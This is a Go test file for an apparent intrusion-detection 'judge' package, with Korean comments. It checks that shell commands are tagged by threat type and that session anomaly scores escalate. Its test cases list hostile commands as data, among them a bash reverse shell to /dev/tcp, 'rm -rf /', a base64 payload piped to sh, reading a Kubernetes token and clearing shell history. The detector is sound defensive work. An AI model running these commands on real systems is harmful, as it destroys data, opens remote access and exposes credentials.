package judge

import (
	"strings"
	"testing"
)

func codes(sigs []Signal) string {
	out := []string{}
	for _, s := range sigs {
		out = append(out, s.Code)
	}
	return strings.Join(out, ",")
}

func TestLine(t *testing.T) {
	cases := []struct{ line, want string }{
		{"kill -9 1", "signal"},
		{"sleep 300 & p=$!; kill -9 $p", "signal"},
		{"/usr/bin/pkill -f java", "signal"},
		{"nohup timeout -s 9 5 killall app", "signal"},
		{"history -c", "history"},
		{"unset HISTFILE", "history"},
		{"chmod 4755 /tmp/y", "tamper"},
		{"chmod u+s /tmp/y", "tamper"},
		{"chmod 644 a.txt", ""},
		{"echo x > /etc/hosts", "tamper"},
		{"rm -rf /", "delete"},
		{"rm -rf /tmp/q.txt", ""},
		{"rm -f /etc/issue", "delete"},
		{"cat /var/run/secrets/kubernetes.io/serviceaccount/token", "secret"},
		{"env", "secret"},
		{"env FOO=1 curl x", "tool"},
		{"echo aWQ= | base64 -d | sh", "encoded"},
		{"bash -i >& /dev/tcp/1.2.3.4/4444 0>&1", "reverse-shell"},
		{"su -s /bin/sh nobody -c id", "privesc"},
		{"ls -la", "discovery"},
		{"cd /app && ls", "discovery"},
		{"echo kill", ""},
	}
	for _, c := range cases {
		if got := codes(Line(c.line)); got != c.want {
			t.Errorf("%q: %q, want %q", c.line, got, c.want)
		}
	}
}

// 다른 사람이 들어와 kill 한 번만 쳐도 이상이다. 둘러보기만으로는 이상이 아니다.
func TestSession(t *testing.T) {
	s := NewSession()
	for _, l := range []string{"id", "ls", "ps aux", "ls", "hostname"} {
		if r := s.Add(l); r.Level != "" {
			t.Fatalf("둘러보기만으로 이상: %q %+v", l, r)
		}
	}
	if s.Score() != 0.2 {
		t.Fatalf("둘러보기 상한 0.2: %v", s.Score())
	}
	r := s.Add("kill -9 1")
	if !r.Raised || r.Level != LevelAnomalous || r.Score != 0.7 || r.Signals[0].Code != "signal" {
		t.Fatalf("kill 로 이상: %+v", r)
	}
	if r := s.Add("kill -9 2"); r.Raised || r.Score != 0.7 {
		t.Fatalf("같은 신호는 한 번: %+v", r)
	}
	r = s.Add("history -c")
	if !r.Raised || r.Level != LevelCritical || r.Score != 1 {
		t.Fatalf("기록 지우기까지 하면 심각: %+v", r)
	}
	if r := s.Add("rm -rf /"); r.Raised || r.Level != LevelCritical {
		t.Fatalf("심각에서 더 오르지 않는다: %+v", r)
	}
	if got := s.Add("ls").Signals; got[len(got)-1].Code != "discovery" || !strings.Contains(got[len(got)-1].Match, "hostname") {
		t.Fatalf("둘러보기는 한 줄로 묶는다: %+v", got)
	}
}
